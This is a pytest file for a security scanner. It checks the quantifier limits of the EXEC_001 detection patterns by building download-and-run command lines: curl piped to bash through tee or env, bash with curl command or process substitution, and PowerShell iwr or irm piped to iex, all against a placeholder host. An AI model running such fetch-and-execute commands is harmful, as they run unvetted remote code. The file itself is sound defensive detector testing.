"""The reach of the new EXEC_001 patterns is bounded, and each bound is pinned on both sides.

Every quantifier the review fix added to EXEC_001 has a limit (review finding SECURITY-1: the
patterns stay linear, no nested unbounded quantifier). A line that is exactly at a limit is read;
a line one step past it is not. The limits are the ones of the spec's own patterns (200 characters
between a downloader and the pipe, 120 between `iex` and the downloader) and these of the fix: five
arguments of `tee`, two `tee` hops, two launchers (`sudo` or `env`) and three options of a shell.
Each line is built from parts at test time and read by the compiled patterns of the constant.
"""

from typing import Final

import pytest

from yakiire.security.rules.patterns import compiled

URL: Final = "https://x.example/install.sh"
PIPE: Final = "|"

GAP_LIMIT: Final = 200  # between a downloader and the pipe
WRAPPED_GAP_LIMIT: Final = 120  # between `iex` and the downloader inside it
TEE_ARGUMENT_LIMIT: Final = 5
TEE_HOP_LIMIT: Final = 2
LAUNCHER_LIMIT: Final = 2
OPTION_LIMIT: Final = 3


def reads(line: str) -> bool:
    """True if any pattern of EXEC_001 finds a download that runs in `line`."""
    return any(pattern.search(line) for pattern in compiled("EXEC_001"))


def pipe_after_gap(downloader: str, tail: str, gap: int) -> str:
    return f"{downloader}{' ' * gap}{PIPE} {tail}"


def tee_with_arguments(count: int) -> str:
    arguments = " ".join(f"/tmp/a{index}" for index in range(count))
    return f"curl {URL} {PIPE} tee {arguments} {PIPE} bash"


def tee_hops(count: int) -> str:
    hops = f" {PIPE} ".join("tee /tmp/a" for _ in range(count))
    return f"curl {URL} {PIPE} {hops} {PIPE} bash"


def launchers(count: int) -> str:
    return f"curl {URL} {PIPE} {' '.join(['env'] * count)} bash"


def options_before_substitution(count: int) -> str:
    options = " ".join(f"-{letter}" for letter in "abcdef"[: count - 1]) + " -c"
    return f'bash {options} "$(curl {URL})"'


def options_before_process(count: int) -> str:
    options = " ".join(f"-{letter}" for letter in "abcdef"[:count])
    return f"bash {options} <(curl {URL})"


AT_THE_LIMIT: Final[tuple[tuple[str, str], ...]] = (
    ("gap-shell", pipe_after_gap("curl", "/bin/bash", GAP_LIMIT)),
    ("gap-powershell", pipe_after_gap("iwr", "iex", GAP_LIMIT)),
    ("gap-wrapped-powershell", f"iex{' ' * WRAPPED_GAP_LIMIT}irm {URL}"),
    ("tee-arguments", tee_with_arguments(TEE_ARGUMENT_LIMIT)),
    ("tee-hops", tee_hops(TEE_HOP_LIMIT)),
    ("launchers", launchers(LAUNCHER_LIMIT)),
    ("options-before-substitution", options_before_substitution(OPTION_LIMIT)),
    ("options-before-process", options_before_process(OPTION_LIMIT)),
)

PAST_THE_LIMIT: Final[tuple[tuple[str, str], ...]] = (
    ("gap-shell", pipe_after_gap("curl", "/bin/bash", GAP_LIMIT + 1)),
    ("gap-powershell", pipe_after_gap("iwr", "iex", GAP_LIMIT + 1)),
    ("gap-wrapped-powershell", f"iex{' ' * (WRAPPED_GAP_LIMIT + 1)}irm {URL}"),
    ("tee-arguments", tee_with_arguments(TEE_ARGUMENT_LIMIT + 1)),
    ("tee-hops", tee_hops(TEE_HOP_LIMIT + 1)),
    ("launchers", launchers(LAUNCHER_LIMIT + 1)),
    ("options-before-substitution", options_before_substitution(OPTION_LIMIT + 1)),
    ("options-before-process", options_before_process(OPTION_LIMIT + 1)),
)


@pytest.mark.parametrize(("name", "line"), AT_THE_LIMIT, ids=[name for name, _ in AT_THE_LIMIT])
def test_a_line_exactly_at_a_limit_is_read(name: str, line: str) -> None:
    assert reads(line), line


@pytest.mark.parametrize(("name", "line"), PAST_THE_LIMIT, ids=[name for name, _ in PAST_THE_LIMIT])
def test_a_line_one_step_past_a_limit_is_not_read(name: str, line: str) -> None:
    assert not reads(line), line
